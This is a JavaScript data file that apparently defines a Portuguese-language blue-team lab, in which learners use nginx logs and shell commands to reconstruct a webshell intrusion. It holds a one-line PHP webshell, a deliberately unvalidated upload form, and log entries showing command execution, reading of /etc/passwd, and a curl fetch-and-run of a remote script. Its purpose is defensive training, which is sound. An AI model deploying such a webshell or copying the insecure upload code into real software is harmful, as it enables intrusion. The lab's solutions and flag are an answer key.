/* Cyber Visual — data/labs/webshell.js
   Blue team, lab 1: como o atacante entrou pelo site (log do nginx, webshell, causa raiz).
   Formato: ver data/labs/terminal.js. IPs dos cenários vêm das faixas reservadas para documentação
   (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24). */
(function () {
  const L = [];
  const UA = {
    chrome: '"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"',
    phone: '"Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Mobile Safari/537.36"',
    bot: '"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"',
    curl: '"curl/8.5.0"'
  };
  const add = (ip, t, req, st, b, ua, ref) => L.push(`${ip} - - [03/Dec/2026:${t} -0300] "${req} HTTP/1.1" ${st} ${b} "${ref || '-'}" ${ua}`);
  const V = n => '192.0.2.' + n;
  add(V(14), '01:12:40', 'GET /', 200, 5120, UA.chrome);
  add(V(14), '01:12:41', 'GET /static/app.css', 200, 18213, UA.chrome, 'https://loja.aurora-tech.com/');
  add(V(37), '01:40:02', 'GET /produtos?id=12', 200, 7342, UA.phone);
  add(V(37), '01:40:19', 'GET /produtos?id=31', 200, 7120, UA.phone);
  add(V(52), '02:10:55', 'GET /', 200, 5120, UA.chrome);
  add(V(52), '02:11:07', 'GET /carrinho', 200, 3904, UA.chrome, 'https://loja.aurora-tech.com/');
  const A = '203.0.113.45';
  ['/.env', '/wp-admin/', '/wp-login.php', '/phpmyadmin/', '/admin/', '/backup.zip', '/.git/config', '/server-status', '/api/v1/users', '/config.php.bak'].forEach((u, k) => add(A, `02:51:${String(10 + k * 2).padStart(2, '0')}`, 'GET ' + u, 404, 162, UA.bot));
  add(A, '02:51:34', 'GET /upload.php', 200, 1488, UA.bot);
  add(V(37), '02:53:12', 'GET /produtos?id=7', 200, 7311, UA.phone);
  add(A, '02:58:03', 'POST /upload.php', 200, 211, UA.bot, 'https://loja.aurora-tech.com/upload.php');
  add(A, '03:01:17', 'GET /uploads/avatar.php?cmd=id', 200, 54, UA.curl);
  add(A, '03:01:40', 'GET /uploads/avatar.php?cmd=uname+-a', 200, 112, UA.curl);
  add(A, '03:02:05', 'GET /uploads/avatar.php?cmd=cat+/etc/passwd', 200, 1702, UA.curl);
  add(V(52), '03:03:44', 'GET /', 200, 5120, UA.chrome);
  add(A, '03:05:22', 'GET /uploads/avatar.php?cmd=curl+-fsSL+http://198.51.100.23/k.sh+-o+/tmp/k.sh', 200, 0, UA.curl);
  add(A, '03:05:49', 'GET /uploads/avatar.php?cmd=sh+/tmp/k.sh', 200, 0, UA.curl);
  add(V(14), '07:58:31', 'GET /', 200, 5120, UA.chrome);
  add(V(88), '08:02:10', 'GET /produtos?id=12', 200, 7342, UA.phone);
  const LOG = L.join('\n') + '\n';

  window.LABS = window.LABS || [];
  window.LABS.push({
    id: 'webshell', mod: 'blue', n: 1,
    title: 'Webshell: como o invasor entrou',
    lede: 'No lab de processos, o minerador rodava como www-data, o usuário do site. Volte ao log do nginx para descobrir como o atacante entrou, o que ele executou e qual falha permitiu tudo.',
    min: 20, lvl: 'Intermediário',
    cmds: ['tail', "awk '{print $1}'", 'grep IP', 'find -name', 'cat'],
    cfg: {
      user: 'ana', host: 'srv-web', sudo: true,
      users: { ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' }, 'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' } },
      dirs: { '/var/log/nginx': { owner: 'root', group: 'adm', mode: '755' }, '/var/www': { owner: 'www-data', mode: '755' }, '/var/www/site': { owner: 'www-data', mode: '755' }, '/var/www/site/uploads': { owner: 'www-data', mode: '755' } },
      files: {
        '/var/log/nginx/access.log': { c: LOG, owner: 'www-data', group: 'adm', mode: '640' },
        '/var/www/site/index.php': { c: '<?php include "inc/catalogo.php"; render_home(); ?>\n', owner: 'www-data' },
        '/var/www/site/upload.php': { c: "<?php\n// envio de foto de perfil dos clientes\nif (isset($_FILES['foto'])) {\n  $destino = 'uploads/' . $_FILES['foto']['name'];\n  move_uploaded_file($_FILES['foto']['tmp_name'], $destino);\n  echo 'Foto enviada!';\n}\n?>\n<form method=\"post\" enctype=\"multipart/form-data\">\n  <input type=\"file\" name=\"foto\"> <button>Enviar</button>\n</form>\n", owner: 'www-data' },
        '/var/www/site/uploads/cliente-1043.jpg': { c: 'JFIF', owner: 'www-data', size: 48211, mt: 'Nov 28 14:02' },
        '/var/www/site/uploads/cliente-2210.jpg': { c: 'JFIF', owner: 'www-data', size: 51870, mt: 'Dec  1 10:44' },
        '/var/www/site/uploads/avatar.php': { c: "<?php system($_GET['cmd']); ?>\n", owner: 'www-data', mt: 'Dec  3 02:58' },
        '/home/ana/chamado.txt': 'Chamado #4472: descobrir como o minerador chegou ao srv-web.\nO processo rodava como www-data, o usuário do nginx/PHP.\n'
      }
    },
    tasks: [
      { t: 'Ler o log do site', sol: 'tail -n 15 /var/log/nginx/access.log',
        d: 'Cada linha do log de acesso do nginx tem: <b>IP</b> de quem pediu, <b>data</b>, a <b>requisição</b> (método e caminho), o <b>código de resposta</b> (200 deu certo, 404 não existe), o tamanho da resposta em bytes, a página de onde a pessoa veio (<i>referer</i>) e o navegador (<i>user-agent</i>), que o próprio cliente informa e pode ser falso. Veja o fim do arquivo: <code>tail -n 15 /var/log/nginx/access.log</code>.',
        hint: 'tail -n 15 /var/log/nginx/access.log',
        ok: c => c.ok && /^(sudo )?(head|tail|cat|less)\b.*nginx\/access\.log$/.test(c.line) },
      { t: 'Quem mais acessou', sol: "awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn",
        d: 'O IP é o 1º campo de cada linha. Conte quantas requisições cada IP fez, com o mesmo truque do lab de logs: <code>awk \'{print $1}\' /var/log/nginx/access.log | sort | uniq -c | sort -rn</code>.',
        hint: "awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn",
        ok: c => c.ok && /awk\b.*\$1/.test(c.line) && /uniq -c/.test(c.line) },
      { t: 'Seguir o suspeito', sol: 'grep 203.0.113.45 /var/log/nginx/access.log',
        d: 'Um IP se destaca. Filtre tudo o que ele fez: <code>grep 203.0.113.45 /var/log/nginx/access.log</code>. Repare na sequência: vários <b>404</b> seguidos (um <b>scanner</b> procurando arquivos esquecidos), depois um <b>POST</b> no formulário de envio e, logo em seguida, pedidos a um arquivo <code>.php</code> dentro de <code>/uploads</code>.',
        hint: 'grep 203.0.113.45 /var/log/nginx/access.log',
        ok: c => c.ok && /^(sudo )?grep\b.*203\.0\.113\.45.*access\.log$/.test(c.line) },
      { t: 'Achar o arquivo plantado', sol: 'find /var/www/site/uploads -name "*.php"',
        d: 'A pasta de uploads devia ter só fotos. Procure scripts PHP nela: <code>find /var/www/site/uploads -name "*.php"</code>. As aspas evitam que o terminal troque o <code>*</code> antes de o find receber.',
        hint: 'find /var/www/site/uploads -name "*.php"',
        ok: c => /^(sudo )?find\b.*uploads/.test(c.line) && /avatar\.php/.test(c.out) },
      { t: 'Ler o webshell', sol: 'cat /var/www/site/uploads/avatar.php',
        d: 'Leia o arquivo. Uma linha de PHP que pega o parâmetro <code>cmd</code> da URL e roda no sistema é um <b>webshell</b>: um terminal remoto pelo navegador, com as permissões do usuário do site (www-data).',
        hint: 'cat /var/www/site/uploads/avatar.php',
        ok: c => c.ok && /^(sudo )?(cat|less)\b.*avatar\.php$/.test(c.line) },
      { t: 'O que ele executou', sol: 'grep "cmd=" /var/log/nginx/access.log',
        d: 'Como os comandos vão na URL, o log guardou cada um. Liste: <code>grep "cmd=" /var/log/nginx/access.log</code>. No log, o <code>+</code> representa um espaço. Dá para ver o reconhecimento (<code>id</code>, <code>uname</code>), a leitura do <code>/etc/passwd</code> e o download do script que instalou o minerador.',
        hint: 'grep "cmd=" /var/log/nginx/access.log',
        ok: c => c.ok && /^(sudo )?grep\b.*cmd=.*access\.log$/.test(c.line) },
      { t: 'A causa raiz', sol: 'cat /var/www/site/upload.php',
        d: 'Por que o upload aceitou um <code>.php</code>? Leia o código do formulário: <code>cat /var/www/site/upload.php</code>. Ele grava o arquivo com o <b>nome que o usuário mandou</b>, sem conferir extensão nem tipo, numa pasta onde o servidor executa PHP.',
        hint: 'cat /var/www/site/upload.php',
        ok: c => c.ok && /^(sudo )?(cat|less)\b.*\/upload\.php$/.test(c.line) },
      { t: 'Enviar a flag', sol: 'submit CV{id}', flag: true,
        d: 'Qual foi o <b>primeiro comando</b> que o atacante rodou pelo webshell? Envie no formato <code>submit CV{comando}</code>.',
        hint: 'É o valor de cmd= na primeira linha que acessa avatar.php.',
        ok: c => c.flag === 'CV{id}' }
    ],
    end: 'Você reconstruiu a invasão: <b>varredura</b> (vários 404), <b>upload</b> de um webshell por um formulário sem validação, <b>execução de comandos</b> como www-data e o download do minerador. A correção da causa raiz: aceitar só extensões e tipos permitidos (lista de permitidos), renomear o arquivo, guardar uploads fora da pasta servida ou sem execução de PHP, e um WAF na frente. Isso é a falha de <b>upload sem restrição</b> da lição Ataques a aplicações web.'
  });
})();
